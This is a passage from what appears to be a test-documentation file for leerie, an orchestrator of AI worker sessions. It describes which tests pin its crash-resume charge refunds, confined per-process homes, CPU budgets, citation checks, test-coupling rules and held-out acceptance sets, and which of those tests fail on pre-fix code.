fail (and `tests/test_round_charge_pause.py`'s pause case), and with the
rollback's `end_sha` dropped the third.
`tests/test_redrive_round_finished_from_record.py` (9 tests, #703) pins
DESIGN §6 *A delivery re-drive group whose commit is on record is finished,
never redone* and §13 *A round finished from its record draws its count
again*, on the real `_run_delivery_redrive` and `_resolve_in_flight_redrive`
over a real staging tree (the `World` of `tests/test_delivery_redrive.py`),
killed by a real SIGKILL in a forked child: a group killed after its commit
is finished on resume with one implementer session, its commit shipped and
its count drawn once; a measurement recorded for the commit is not taken
again; the first resolution (as `_run_phases` makes it) finishes the group;
commits past the record are taken back and only that step redone; staging
that does not descend from the record, or is not clean on it, is rolled
back and redriven; a finish
cut off again is rolled back with its count spent; and a finish cut off by
leerie's own pause, however often, is still finished. Six fail on the
pre-fix code and with the finish disabled (the implementer is driven twice);
the other two pin the rollback branches both keep. The group killed after
its commit and the finish cut off again also read the round ceiling's count (`_redrive_rounds_spent`, DESIGN §13 *A round
handed back spends no budget of any kind*): a group finished from its record
carries no `interrupted` mark and counts as one spent round, and a finish cut
off again is marked `{refunded: false}` and counts with its redo, as the
owner's counter does; the first fails with a finished group marked handed
back.
Its ninth drives the real re-drive over the #699 own-probe trade
(`tests/test_ratchet_watches_probe_made_pass.py`'s replay) and ends the
process between round 2's rollback write-ahead (`_rewind_ahead`) and its
reset: the resume finishes the group from its record, rolls it back for the
trade and records the pair once, and contests nothing, because the verdict
reads earlier groups' trades from `in_flight.verdict.trade_pairs`. Read from
the running record instead, the replay meets the group's own pair as an
earlier group's and contests item 1's probe on a single trade. It fails on
origin/main too, where nothing is finished from a record.
`tests/test_round_charge_refund.py` drives every round-charged repair loop
for real (DESIGN §13 *A round a crash interrupted hands its charge back,
once*) — the wave-end blocked and coverage re-drives (each read on the
counter it draws: `redrive_rounds[sid]`, and `coverage_redrive[sid].drawn`
for a coverage round, #609), the completeness
re-drive (alone and nested in a blocked round), the delivery re-drive, the integration repair round and the held-out rewrite —
each interrupted by a real SIGKILL in a forked child and resumed from a
fresh `State` loaded from disk: one kill hands the round back and reruns it,
a kill every time runs each count at most twice and ends, and a kill after
the verdict keeps the charge; a guard derives the round counters from the
code's own cap checks and fails on a draw that records no charge (#505).
Its delivery group undone in process
(`test_a_delivery_group_undone_in_process_hands_back_its_round_and_keys`)
pins that the real `_resolve_in_flight_redrive` hands back both of the
group's charges, its round (`in_flight.charge`) and its evidence keys
(`in_flight.handed`, #544), each once: dropping either call fails it
(`redrive_rounds` reads `{'s1': 2}`, or `evidence_handed` keeps `0:judge`),
and it fails on the code before #505, which has no `_charge_round`.
`tests/test_redrive_marker_clears_per_round.py` (DESIGN §6 *A re-drive
interrupted mid-round is undone, never integrated*; #707) pins that a
wave-end round's in-flight marker ends with that subtask's own verdict, not
its slowest sibling's: the real `phase_execute`, both wave-end re-drives and
the real resume (`State.load`, `_undo_interrupted_redrives`) over a real
repo, with only `_settle_subtask` and the coverage measurement scripted.
Two subtasks are re-driven in one round; `a`'s round settles (blocked:
`unconverged`; coverage: `complete`), then `b`'s session dies. Reloaded from
disk, only `b` is still marked, `a`'s count stays spent (`redrive_rounds`,
`coverage_redrive[a].drawn` read 1), and the resume re-drives `b` alone —
`a` keeps its status, its coverage round is not marked interrupted and its
re-drive commit is merged. Both tests fail on the pre-fix code (both
subtasks marked; `a`'s count handed back to 0), and each fails alone with
only its own loop's fix undone.
`tests/test_settle_claim_is_not_verdict.py` (DESIGN §6 *A settle's claim is
not its verdict*; #878) drives the real `_settle_subtask` over a real git
worktree, with only the implementer worker (it commits and claims
`complete`) and `_run_conformance_phase` scripted, and reads the status from
the state file on disk, as a resume would. A stop (a `BaseException`) inside
the conformer phase, after a conformer commit, leaves `in_progress` on disk,
outside `_SETTLED_STATUSES`; a clean conformer phase settles `complete`; a
`--strict-conformer` `blocked_reason` writes `blocked`; and a stop in the
conformer phase of a completeness re-drive's attempt leaves `in_progress`,
so the real `_undo_interrupted_redrives` resets the branch to the
re-drive's start and clears its marker. On main 05999ab52 the first, third
and fourth fail (`complete` on disk); the second is the positive control.
Each part of the fix undone fails its own tests: the claim's status write
(the first and fourth), the strict return's `blocked` (the third), the
success return's `complete` (the second).
`tests/test_round_charge_pause.py` (DESIGN §13 *An account pause is not
charged*, *Each hand-back is announced once*; #639) drives the real `main()`
with only `_orchestrate` stubbed — it draws a round on the run's `State`,
has the load's refund use the round's once (a crash), redraws the same
count and raises `TerminalAuthFailure`, a rate-limit `RateLimitedExit` or an
out-of-credits one — and reloads from disk: the saved record carries
`paused` (`login`, `rate_limit`, `out_of_credits`) and the load hands the
round back to 0 with `round_refunds` still naming only the crash's draw. The
same history unmarked (a crash) keeps the round spent. The real delivery
re-drive cut off by a rate-limit pause three times in a row reads
`redrive_rounds {'s1': 0}` after each resume, records no `round_refunds`,
then reaches its verdict on the fourth with one round charged, each
resume continuing on the commits the pause left (#884); a group's
evidence key (#544) whose once a crash used is handed back by
`_resolve_in_flight_redrive` on each of two login pauses; and one `State`
loading an open charge four times logs its hand-back once. Six of the seven
fail on the code before #639 (the crash case passes there, as it must);
undoing the paused branches and the once-per-owner log fails the same six,
and removing only `main()`'s `_mark_round_charges_paused` calls fails the
three `main()` cases. `tests/test_terminal_auth_routing.py`'s executed
auth-handler body also asserts the open charge it is given comes out marked
`login`.

## Every confined process has its own home

`tests/test_confined_home.py` (DESIGN §6 *Every confined process has its own
home*). On any host: no grant names `GNUPGHOME`; every kind but the toolchain
kind names `$HOME` and the toolchain home layer beneath it, drops nothing and
sets no `HOME`; the toolchain kind's `HOME` is the layer, granted for writing,
with no layer beneath it and every store variable dropped (`_grant_env`
executed, not read); a worker names its home and the layer; a home beneath
`/tmp`, or one holding it, asks for no overlay; the shim is asked for the home
only when isolated; and, under the real shim, a toolchain command writes
`~/.rustup` into the layer and sees none of the store variables leerie's own
environment holds. In a leerie container (LEERIE_TEST_CONTAINER_IMAGE, the
`leerie-container` profile loaded where AppArmor is), over leerie's real
`_require_confinement`, `_measurement_grants` and `_run_streaming`: a write
lands in the process's own home (`statfs` an overlay) over the layer's file;
a second process sees neither; the real home and the layer are unchanged;
128 MiB written to the home then a normal exit, an error, a timeout, and a
`SIGKILL` of the shim followed by the tree kill each leave no shared memory
in the container's cgroup, no mount and nothing in `/tmp`; a home filled
past a 16 MiB limit raises `ConfinementRefused` naming the home; and the
toolchain kind's home writes are seen at `~` by the next measurement.
`tests/test_home_leerie_ownership.py` pins the image's home made root-owned
before `useradd` (a launch died "git user.email is not configured" without
it, the home 0700 and owned by an uid rootless does not map).
The tree home layer (DESIGN §6 *Every confined process has its own home*, 4):
`tests/test_confined_home.py` pins that no store variable moves what an install
keeps beneath `~` (`PYTHONUSERBASE`, `CARGO_HOME`, `WORKON_HOME`,
`DOTNET_CLI_HOME`, `BUNDLE_USER_HOME`) and `_with_user_scripts` is gone; the
install kind in a run tree writes `<tree-stores>/<tree>/home` as its home's
upper, every other kind reads it on top of its home once made, the toolchain
kind and another tree never; and in the container an install's
`~/.local/bin/kept` runs from the next measurement, lands in the layer on disk,
never in the real home, and is absent from another tree.
`tests/test_worker_sees_tree_install.py` runs, where isolation works, a script
leerie's install put in `~/.local/bin` from the falsifier's confined process.
`tests/test_user_scripts_on_path.py` is removed with `_with_user_scripts`.

## A prompt names only the tools its worker can call

`tests/test_prompts_name_only_granted_tools.py` (DESIGN §7 *A prompt names only
the tools its worker can call*) pairs every `claude_p` call in leerie.py with the
prompts its `system_prompt` is built from (`_load_prompt` literals, followed
through locals, closures, forwarding helpers' parameters and `**dict(...)`
spreads; includes expanded) and the bare tool names its `allowed_tools` grants,
plus the CLI's ungated `Read` and `StructuredOutput`. It fails when a prompt
names a `KNOWN_TOOLS` name that any one of its workers cannot call. An
anti-vacuity arm requires every shipped worker prompt to be paired with at least
one call, every call to resolve to its prompts (`leerie replay`'s, which
re-sends a recorded prompt, is the one exception: `_SENDS_NO_SHIPPED_PROMPT`)
and its tools, and `delivery_judge.md` to reach both the delivery judge and the
ratchet. A matcher arm pins what counts as naming a
tool (backticked, or a whole word; a name that is also an English word, such as
`Read` or `Write`, only where it does not begin a sentence) and what does not
(`Task-Context`, "Read the file."). Falsified on origin/main
3f73fd78's prompts: red, naming 12 prompts across 13 (prompt, worker) pairs.

## An absence claim no search checked is no verdict

`tests/test_unchecked_absence_no_verdict.py` (DESIGN §8 *The judge cites, and
code checks every citation*) runs the real `_verify_delivery_cite`,
`_delivery_screen_sample`, `_delivery_uninspected` and `_delivery_judge_unmet`
(only `claude_p` stubbed) over a real git tree: an `ABSENT` regex `git grep -E`
cannot read (`(?i)…`) or an empty one is `bad_regex`, in
`_ABSENT_UNCHECKED` with `absent_unmeasured`; a met part only it holds back is
`not_inspected` and re-asked, never an unmet vote; the #748 pass (three met
samples, two citing `(?i)`) no longer confirms the item unmet; a made-up quote
beside it still refutes; an absence a search found still refutes. Four of the
five fail on the pre-fix code (barnacle batch 2 #748: item 0 confirmed unmet
on two `(?i)` citations; 13 of 102 absence citations on met parts across both
batches).

## A citation that shows nothing is no verdict

`tests/test_unshown_cite_no_verdict.py` (DESIGN §8 *Delivery detection*, #587)
generalises the section above from the unchecked absence to its class,
`_DELIVERY_CITE_SHOWS_NOTHING` (`_ABSENT_UNCHECKED |
_DELIVERY_CITE_NOT_BASE_FAILING`). It runs the real `_verify_delivery_cite`,
`_delivery_screen_sample`, `_delivery_uninspected` and `_delivery_judge_unmet`
(only `claude_p` stubbed) over a real git tree with a real `_ExecutedRecord`
base status for a run-written test file. A citation of its import line is
`test_outside_case`, and one of a case passing on the base is
`test_passes_on_base`. A met part held back only by either is `not_inspected`
and re-asked, never an unmet vote, while a made-up quote beside it still
refutes. The #587 pass is a constraint item judged hunk by hunk through
`_sample_entries` (`over: run_additions`), every hunk found met and the test
file's hunk cited by its own import. Before the fix it was confirmed unmet
(`unmet_votes 3, rejected 3, unmet_parts []`); now it is unknown,
`not_inspected`, and listed for a human. As a control, the same pass citing
verified code is met. With the rule reverted to `_ABSENT_UNCHECKED` alone, two
of the five fail: the screen test and the #587 pass.

## A test whose imports reach no production file is coupled to every change

`tests/test_unreached_test_coupling.py` (DESIGN §9 *A command the task
forbids*) runs the real `_coupled_test_files` and `_measure_axes` (only the
command run stubbed) over a real git tree. A test that imports nothing of the
product and names no production file (a tree-reading guard, a test of a
test-support module) is coupled to every change. A test case whose text
names a changed data, config or fixture file (outside both import graphs, any
language) by path, basename or directory name is coupled to it, and near it,
whatever else it imports; the data file's own reach stays unknown in
`_change_reach` (`tests/test_data_file_test_coupling.py`,
`tests/test_data_file_near_reach.py`). A data file's readers never displace a
tree-reading guard: `tests/test_data_change_keeps_tree_guard.py` keeps a test
that imports nothing and names nothing coupled to a data-only change, a data
plus source change and a document change (barnacle #800). A test that names a
production file (an end-to-end test spawning a script, in JS/TS or Python) is
coupled to every change too, not to that file only (#605). An import-coupled test keeps its import coupling,
`direct=True` stays imports-only, and a forbidden suite's scoped replacement
runs the guard. `_change_reach` reaches every import-less test from
every change, so the narrowing never carries its pass, and a path no graph
holds stays unknown. Four of the five fail on the pre-fix code; the `direct`
one passes on both. Barnacle #800 (0.95.0): the shipped tree's scoped set was the
666 import-coupled files without the repository's vocabulary guard. With this
change it is 756 files and includes it. The guard fails on that tree and passes
on its base. The shared `_coupled_repo` fixture in
`tests/test_forbidden_commands.py` now has `tests/test_other.py` import the
unchanged `pkg/other.py`, and `tests/test_one_measurement_per_change.py`'s
`Run` and `js` fixtures give `tests/test_other.py`, `src/other.test.ts` and
`src/helped.test.ts` a production import, since a test importing nothing is
now coupled to, and reached by, every change.

`tests/test_tree_scanning_guard_coupling.py` (#605, barnacle #920 run
b13-891) builds a real git tree shaped like that run's: a guard that walks
`src/`, imports nothing of the product, allowlists `src/lib/http.ts`, and
holds `out.push`, beside a production `push`. The change adds a bare request
to a file the allowlist does not name. `_coupled_test_files`, `_change_reach`
and the forbidden suite's replacement (`_measure_axes`, only the command run
stubbed) each select the guard, and still leave out the test no change
reaches. A fourth test (tree-sitter only) has the allowlist name the changed
file and pins that `_name_coupled_tests` keeps the guard although its `push`
matches a product definition. On the pre-fix code all four fail: the first
three because naming files bounded the guard's reach, the fourth because a
shared word narrowed it. Undoing either half of the fix alone fails its own
tests.

## A test that names a directory whole lists it

`tests/test_tree_listing_test_coupling.py` (DESIGN §9 *A test that names a
directory whole lists it*, #670, funeralworks on 0.113.76) builds a real git
tree shaped like that run's: a typography guard that imports a style helper of
the product and walks `src/app` and `src/components`, a guard that imports the
same helper and globs `src/components/**/*.tsx`, a test naming
`src/components` only on the way to `card.tsx`, and one computing a name there.
The forbidden suite's replacement (`_measure_axes`, only the command run and
the install stubbed) runs both guards when the run adds
`src/components/hero.tsx`, and neither of the other two; `_coupled_test_files`
and `_change_reach` hold both guards for a change to `card.tsx` beside its own
test, with the path's reach still known; an added file reaches its listers and
stays unknown; a change outside every listed directory couples no lister; and
`_listed_paths`' values are pinned (a path to a file, a computed tail, a bare
wildcard name nothing; a list of paths, a glob, a path relative to the test
do). All five fail on origin/main 4491feed (0.113.77): the replacement ran
nothing, since no test was coupled. With `_tree_listers` returning nothing,
four fail (the `_listed_paths` values test does not call it), and so does
`tests/test_scoped_replacement_by_name.py`'s reader test, which now expects
the test listing `scripts` to run.

## A limit the task puts on which tests run binds leerie's own runs

`tests/test_test_selection_limit.py` (DESIGN §9 *A limit the task puts on which
tests run binds leerie's own runs*, #826) runs the real `_process_constraints`,
`_forbidden_draw_union`, `_measure_axes`, `_scoped_test_replacement`,
`_record_command` and `_test_selection_limit_check` over a real git tree whose
one module every test imports; only the command run and the install are
stubbed, the stub writing its record through `_record_command` as the spawner
does. A limit whose quote is in the task is kept, one whose quote is not is
dropped and recorded; an extractor draw types the limit the classifier missed;
both schemas carry it; a kept limit forbids the repository's test command
whole (`from_limit`), a scoped run of it still allowed, with no twin beside a
task's own whole-suite forbid. Under the limit only the test file the run added runs
(the three other coupled files counted and named), the limit scopes the test
axis with no forbidden command at all, a forbidden suite alone keeps its
name-coupled selection (the control), and with no touched test file nothing runs
(`forbidden_no_touched_tests`). The measurement's record declares its
`test_files`; the check counts it and finds no violation, then reports a run of
the command whole and one naming an untouched file (and ignores an undeclared
install); a test file touched then reverted stays within the limit; without a
limit nothing is checked; final detection's `_settle_test_selection_limit`
hands the check to the row of the item stating the limit and no other, and
reports a violation. Needs tree-sitter. Eleven of the twelve fail on
origin/main 70d335bec (the control passes): the selection ran
`tests/test_area.py tests/test_area_more.py tests/test_area_new.py`, the
unforbidden axis ran no scoped selection, and no-touched ran a selection.
Mutations: the touched-only selection undone (6 fail), the axis routed only on a
forbidden hit (1), no `test_files` declared (2), the allowed set read from the
final diff rather than every commit (1), no whole-suite entry from the limit
(1), the check not copied onto the row (1).

## A forbidden suite's replacement runs the tests of what changed

`tests/test_scoped_replacement_by_name.py` (DESIGN §9 *A command the task
forbids*, #591) runs the real `_measure_axes`, `_scoped_test_replacement` and
`_name_coupled_tests` over a real git tree whose one module every test imports
(plus a guard that reads it), so file coupling selects the whole suite (the
premise test pins that). Only the command run and the install are stubbed. A
changed function runs only the tests referencing it (and the guard), rendered in
the repo's CI form (`-n 4 --timeout=600`), with the two importers left out
counted (`not_run`) and named in the "Needs human verification" entry; a helper
no test references runs none of its caller's tests; a changed module-level
binding runs the test naming it; a binding nothing references couples no test
(never the file's importers); a selection holding every test file is never run
(`forbidden_whole_suite_selection`); a comment names nothing; a decorator line
names its function, a method body its class, a nested function its top-level
function, an import nothing, a continuation line its statement's binding; a word
in a string or a comment is no reference; a changed file is read by its path, or
by a file name that is no word of code, never by a word (`bin/area`, named like
a function) or by its directory named on the way to another file
(`scripts/other.sh`), while a test listing the directory whole
(`os.listdir('scripts')`) reads it (#670); a file no parser reads has unknown
names. Needs tree-sitter (skipped without it). Seven of the twelve fail on
origin/main 543eb1ec (0.113.40, #592's rule). Mutations, each failing tests of
the file: naming every enclosing definition (2), `_data_readers`' needles in
place of `_path_readers` (1), words of the text in place of identifiers (1), an import's first
identifier (1), falling back to the file's whole coupling when no test
references a changed name (3).
`tests/test_data_file_test_coupling.py::test_scoped_replacement_includes_the_reader`
now pins that a reader naming only the data file's directory (`join("zeta",
name)`) is not run by the replacement and is named in the "Needs human
verification" entry instead.
Three fixtures whose every test file was coupled to the change — so their
replacement was the whole suite, which a forbid now refuses — each gained one
test file coupled to no change, their assertions unchanged:
`tests/test_runner_operands_never_bounded.py` (`checks/test_other.py`, outside
the `tests` root its control runs), `tests/test_scoped_base_is_measured.py`
and `tests/test_ratchet_empty_start.py`'s #748 test.

## No work rests on the bar a met item has

`tests/test_no_work_falsified.py` (DESIGN §8 *No work rests on the bar a met
item has, so the falsifier is asked first*) runs the real
`_settle_pending_no_work` (through its fail-open wrapper),
`_no_work_unless_falsified` and `_falsify_no_work`; the held-out results on
HEAD and `_falsify_items` (the falsifier worker) are stubbed. With no valid
set, and with every written set fixed on HEAD (barnacle #788's shape), a
required item the falsifier shows unmet disputes the no work: it is asked
with `base_claim` on HEAD over every item but the external one, and its case
becomes the `no_work_dispute` evidence. Passing sets with nothing shown still
end as no work, a failing set disputes without asking the falsifier, a prior
dispute accepts at the bound, a falsifier that cannot run leaves the no work,
and budget exhaustion inside it stops the run. All 7 fail on the pre-fix code,
whose settle takes no models or efforts. `tests/test_acceptance_no_work.py`'s
wiring test now reads the call with them.

Five more in the same file pin DESIGN §8 *A falsifier is asked only what a
probe can observe* at the run's start (#1056), through the same real path
with `claude_p` (the observability typing) and `_falsify_items` stubbed. The
three observability samples run on HEAD before any falsifier sample, over
detection's indices (never the external item nor a whole `test_id_diff`
one), and record `delivery_gate.observability` with that `sha`, its
`reading_only` and its `reading_parts`. The falsifier is then asked only
about the behaviour item and the mixed behaviour-plus-test-outcome item;
`no_work_falsifier.not_asked` names the text-only item, the text-plus-test-
outcome item, the test-outcome-only item and the whole `test_id_diff` item.
A split vote keeps the text items asked, a typing whose samples all fail
withdraws only the two test-outcome items, a run whose every item is
unprobeable draws no falsifier call and ends as no work, and detection on the
same commit reuses the run-start typing with no new sample. All five fail on
the pre-fix code (the reuse test at its first count, no typing having run);
with `_no_work_unprobeable` made to withdraw nothing, four of them and
`tests/test_regression_item_falsified.py`'s no-work test fail. The seven earlier
tests here (through `_falsifier`), and that one, stub the typing to type
nothing.

## A start with no report is an empty start

`tests/test_ratchet_empty_start.py` (DESIGN §8 *A repair that regresses met
work is rolled back*, the execution route) runs real git and real pytest.
Barnacle #748's shape goes through the real acceptance gate: the task forbids
the whole-suite command, and the round starts at the baseline, where the
scoped replacement has nothing to run. The round that breaks `test_mul.py` is
rolled back on a B*-confirmed new failure, and the next round is kept. On the
`test_near_tests_first.py` harness, `_ratchet_exec` with no start report
confirms a broken far test new and types a test failing on the start too
`pre_existing`. The caller's order (near stage, then closure and
`_ratchet_exec`) rejects a round from an unmeasured start. No report on
either side is still unmeasured. 5 of the 6 fail on the pre-fix code; the
no-report-on-either-side test passes on both.

## A file the run left as the base had it is its own base form

`tests/test_unchanged_test_base_form.py` (DESIGN §8 *What an existing test
pins on the base holds on the tree that ships*) runs the real final ID diff
(`_refresh_shipping_test_id_diff`), `_check_existing_behaviour`,
`_redrive_base_form_notes` and `_redrive_base_form_fixed` over real git and a
real confined pytest on `test_existing_behaviour_base_form.py`'s `World`. A
change to `lib.helper` breaks `tests/test_export.py`, which the run never
touched. The diff records the new ID's file (`new_files`). The base-form check
runs that file and lists its case as `changed`. The re-drive gets a
`base_form_case` note for it, and the outcome is `unconverged` with
`existing_behaviour_changed` naming the case. A later commit that leaves the
case failing is counted as fixing nothing, and one that restores
`lib.helper` as fixing it. A diff of another tree adds no file, and only a
test-case file the base had and the tree left unchanged is added. All 5 fail
on the pre-fix code.

## A case once broken stays measured

`tests/test_broken_case_stays_measured.py` (DESIGN §8 *A case once broken
stays measured*, issue #1000) drives `_base_form_regressions` and
`_check_existing_behaviour` over real git, a real confined pytest and real
B* on `test_existing_behaviour_base_form.py`'s `World` (its `extra` puts
files in the base). The run's record holds `tests/test_export.py`'s case as
broken (a `base_form_open` note and a kept attempt that fixed it), and the
file is left as the base had it, with no ID diff naming it.
`_base_form_recorded_files` reads the files from `base_form_open`,
`base_form_driven` and `existing_behaviour`'s `changed` and `task_required`
rows, and nothing else. A tree that breaks the case again is recorded as
`changed` by the shipping-tree check, and the outcome is `unconverged`. A
round's own check, against its start and narrowed to its reach, confirms the
case as that round's change. A test reaching `lib` only through a module
that loads it by name, which `_change_reach` leaves out with its reach
known, is still run when the record names it. A case already failing on the
round's start is `pre_existing`, not the round's. All 5 fail on origin/main.
With the recorded files dropped from the join and the reach exemption, the 4
real-path tests fail. With only the reach exemption dropped, the
narrowed-away test alone fails.

## A worker's share of the CPUs and of the memory is one share

`tests/test_cpu_memory_share.py` (DESIGN §6 *A worker's share of the CPUs and
of the memory is one share*) runs real processes through `_run_contained`
with only the cgroup broker stubbed. Each process writes the CPU set it reads
for itself. A capped command, claiming from a fresh host directory's ledger at
a width of one, reads one CPU; an uncapped measurement alone reads every CPU
(the whole budget of a lone run); a run of one worker reads every CPU; a pin
the kernel refuses is logged and the command reads every CPU.
`_resolve_memory_caps` sets both halves from one `max_parallel` (160 CPUs, a
275.5 GiB slice and 5 give a width of 32 and 55.1 GiB). A worker counts as
live in its run's share after its enroll and before its gate opens, and stops
after its cgroup is destroyed; its session claims nothing. A teardown that
raises (`_cgroup_stat` or `_cgroup_destroy`) still ends its live count, so
the run's demand returns to what it was (mutation: the decrement as a plain
statement after the destroy fails both cases).
`tests/test_slice_aware_memory.py` pins the memory half: never below the build
peak at any slice or `max_parallel`, exactly `slice_max // max_parallel` above
it, and independent of the live sibling count. The two per-run slot tests this
file held are superseded by the host-wide budget (DESIGN §6 *CPU is one
host-wide budget*, which names them and the other edits).

## CPU is one host-wide budget

`tests/test_cpu_budget.py` (DESIGN §6 *CPU is one host-wide budget, and a
command waits for its share of it*) uses real processes, real `flock`s, real
affinity, the real `/proc/stat` and the real shim; nothing of the ledger is
stubbed, and a `budget.json` dated in the future stands in for a known
budget where one is needed. Pure parts: `_cpu_entitlement` gives a run
`⌊budget / runs⌋` (the remainder to the oldest), divides it by the run's live
demand (eight runs' capped commands on 32 CPUs get 4 each, where a reserve
for `max_parallel` absent workers left 1), caps it by a command's ceiling,
and counts a process with no run record as one run more; `_usable_cpus` is the CPUs within
the quota; `_cpu_budget_figure` keeps a fresh figure and re-reads a stale one
under a quota, with no steal term; `_cpu_run_share` is a run's share now,
with no floor, so the shares always sum to the budget (zero for the newest
runs when there are more runs than CPUs).
Across processes: four registered runs running three commands each through
`_run_streaming`, sampled under the ledger lock, never hold more than the
budget counting each run up to its share now, never hold a CPU twice within
one run, never admit a claim before an older claim of its own run, never
change a held claim's CPUs, and every command's affinity, `nproc`,
`os.cpu_count()` and Node's `availableParallelism()` equal its grant at every
sample of its life (`os.cpu_count()` from Python 3.13; on an older
interpreter, which ignores it, the `PYTHON_CPU_COUNT` the command is told —
CI runs 3.10–3.12, `_PY_COUNT`); two runs' simultaneous uncapped measurements (real
`_run_contained`) hold disjoint halves of the CPUs, where before the budget
each saw every CPU (this one fails on the code before the budget); another
run's holder of 3 of 4 CPUs, admitted while it was alone, keeps its tree's 3
while a measurement here entitled to 2 is admitted at once with its whole 2,
the free CPU and one of the holder's (#578); a run arriving while another
holds the whole budget and has its next claim queued gets its 1-CPU probe and
then its measurement's whole share at once, on the holder's CPUs, while the
holder's queued claim still waits (#578: both fail on the code before, never
granted); another run's held claim whose record is longer than 64 KiB (its
label a whole argv) is read whole, and a measurement here is admitted at once
with its whole share, the CPUs the holder does not hold; a held record that
does not parse makes the ledger unusable here, logged, and the claim runs
unbudgeted rather than being taken for a waiter; another process's waiter its
owner never admits has its room set aside, so a measurement here is admitted
at once with its whole share on the other CPUs, and the next claim, which
only that room could serve, waits; a waiter of a process with no run record
has the room its owner would size, one run more than the ledger shows, so
this run, alone on 4 CPUs, gets a 2-CPU claim at once on the other 2 (#585:
all four fail on the code before, never granted); three other runs and this
one divide 9 CPUs (2 here), and a
SIGKILLed run's record is reaped (3 here); a measurement beside three live
workers keeps one unit each for their commands, which are their sessions' and
not counted again (on 8 CPUs whatever the host's: `_host_cpu_list` stubbed,
since a grant is drawn only from the CPUs the process may run on and these
in-process claims pin nothing); a run with no worker live gives its capped command its
whole share, half once one worker is live, and that worker's next command the
whole share once it is alone; a SIGKILLed holder's waiter is admitted; three
processes churning 60 claims each never lose a live record to a reader's reap;
a record appears only under the ledger lock, and locked. The shim pins
`--cpus` and sets `PYTHON_CPU_COUNT`; a pin it is refused is logged and the
command runs on every CPU; a streamed command with no cgroup is still held and
pinned before it runs. A worker's command claims through `worker-shell.py` on
the orchestrator's socket, capped at the width, and holds the claim while a
background child lives; one whose turn comes after the claim's send deadline
still runs; one that cannot claim exits 126; one gone while waiting leaves the
queue; `_invoke` claims nothing for the session and hands the CLI
`--cpu-socket`. Every `_confined_argv` call names `cpus` (None only for the
CLI and `_run_streaming`'s, pinned at its gate); an entry names the ledger in
`_host_shared_dir` before `_require_confinement`; with no host directory a
claim is logged as not budgeted. The broker's `cpu` verb reads the tightest
`cpu.max` from `leerie.slice` up, and the orchestrator caps the budget by it,
logging once when none is readable.

## One probe verdict

`tests/test_probe_verdict_recheck.py` (DESIGN §8 *Delivery re-drive* rule 4): a probe
failing at its quoted assertion is `fail`; one failing in setup or teardown
is `broken`, never `fail`; `_redrive_probe_verdicts`, the final re-check
(`_redrive_recheck_items`) and `_redrive_probe_flips` each return that verdict
for the same run. Confirmation (`_falsifier_gates`) calls the same
`_probe_verdict`; no test here drives confirmation end to end. Those tests stub
`_evaluate_acceptance_sets` with the `failing_run_messages` shape that
`_acceptance_run_placed` returns. `tests/test_probe_objections_recorded_only.py`:
a probe objection is recorded, and one the objection judge overrules changes no
routing, no verdict and withdraws no probe.

`tests/test_probe_verdict_caseless_failure.py` (DESIGN §8 *A probe has one
verdict*, #786) drives the real `_redrive_probe_verdicts` and
`_evaluate_acceptance_sets` with real pytest in the held-out sandbox: a saved
probe whose one case passes, in a file an exit hook ends with status 1, is
recorded in `caseless_failing_files` and reads `unmeasured`, never `fail`; the
same probe's case failing at its assertion still reads `fail`, and a clean pass
reads `pass`.

## A view-build failure is unmeasured, never a discard

`tests/test_acceptance_tree_build_failure.py` drives the real view-build
producers (`git worktree add`, the install step, the acceptance runner) and
pins that an infrastructure failure is recorded as unmeasured with its reason,
never as a discarded (invalid) acceptance set. A persistent `add` failure
carries git's stderr; a persistent install failure carries the install reason;
a transient `add` failure is retried to a valid set; a failed build is not
memoised for the next build.
`tests/test_acceptance_validates_in_view.py` covers the same real-path split
in the view, and `tests/test_acceptance_unmeasured_pr.py` pins that
`phase_acceptance_write` records infrastructure-failed sets apart from
discarded ones.

## A held-out set that is written is kept, whatever stops the phase (#916)

`tests/test_acceptance_written_kept_across_pause.py` drives the real
`phase_acceptance_write`, `_acceptance_write_indices`, `_write_acceptance_set`
(real checkout, install and validation), `_acceptance_measure_unmeasured` and
`_run_phases` over real git and real pytest, `State` re-opened from disk and the
install memo cleared between invocations; only the writer (`claude_p`) is
stubbed, raising the real `RateLimitedExit` for the writers a pause stops, after
writer 1 has returned. Five tests: writer 1's validated set is on disk in
`acceptance_written` before the pause, and the resume spawns writers 2-5 only,
never installs `acceptance-1`'s checkout, and records set 1 equal to what was
validated, with the same files; a set recorded at another commit is written
afresh; a set recorded unmeasured (no verdict) is written again; the unmeasured
re-measure keeps a set finished before a pause and drops
the per-set records in its merge save; the real `_run_phases` records the whole
from a kept set with no writer and drops the per-set records from disk. On
origin/main all five fail. Mutations (measured against the four tests that
existed then): reuse disabled fails 3 (the other-commit test is the one it
leaves green); the `_run_phases` drop removed fails 1; the per-set save removed
fails 4; the base check removed fails the other-commit test. Reusing a recorded
unmeasured set fails the unmeasured test, and 6 of
`tests/test_acceptance_unmeasured_resume.py`'s 12.

## A held-out set that declares no defect file runs nothing (#1055)

`tests/test_acceptance_no_defect_declared.py` drives the real
`_write_acceptance_set` and `phase_acceptance_write` (real checkout, install,
`_validity_tree` and `_run_acceptance_file`, spied on to count what was made
and run) over real git and real pytest; only the writer (`claude_p`) is
stubbed. Five tests, six cases: a set declaring only a control file (passing
or failing on base) and a set whose only defect file is dropped as unreadable
are discarded `no defect file declared` with no validity tree, no file run and
no writer retry; an unreadable support file does not replace that reason; the
phase records it as the discard reason; and, anti-vacuity, a set declaring a
defect file is still validated, both files run, and kept. On origin/main's
code five cases fail (the control runs and the reason is the old one); with
the check disabled, the same five fail.

## A validation run's result is read, not run again, when nothing it measured changed (#1057)

`tests/test_acceptance_validates_in_view.py` drives the real
`_write_acceptance_set` and `_collect_acceptance_set` (real checkout, install,
`_validity_tree` and `_run_acceptance_file`, spied on to count each run and its
tree) over real git and real pytest; only the writer (`claude_p`) is stubbed.
Three new tests: a set whose defect file passes at the own start, its writer
asked once more and returning its files byte-for-byte unchanged, runs each file
once (two runs, not four) and still ends `fixed_on_head_by_execution`, the
retry's note carrying the first pass's case status; a retry that rewrites its
defect file runs both files again on the one tree (the placement changed for
both) and the set is valid; and `_acceptance_validation_key` changes with each
of its inputs (the commit, the file, the kind of run, a sibling's digest, a
file's mode, a file no longer placed). `test_the_own_start_retry_reuses_the_one_tree`
now rewrites its defect file on the retry, so it still sees four runs in the one
tree. On origin/main's code the unchanged-retry test fails (four runs) and the
key test fails (no such function); with the retry's collection not given the
first pass's record, the unchanged-retry test fails.

## The validity tree is kept, one per commit (#889)

`tests/test_validity_tree_shared.py` drives the real `_acceptance_write_indices`,
`_write_acceptance_set`, `_validity_tree` and kept-tree path over real git and
real pytest, with only the writer stubbed. Three sets written side by side
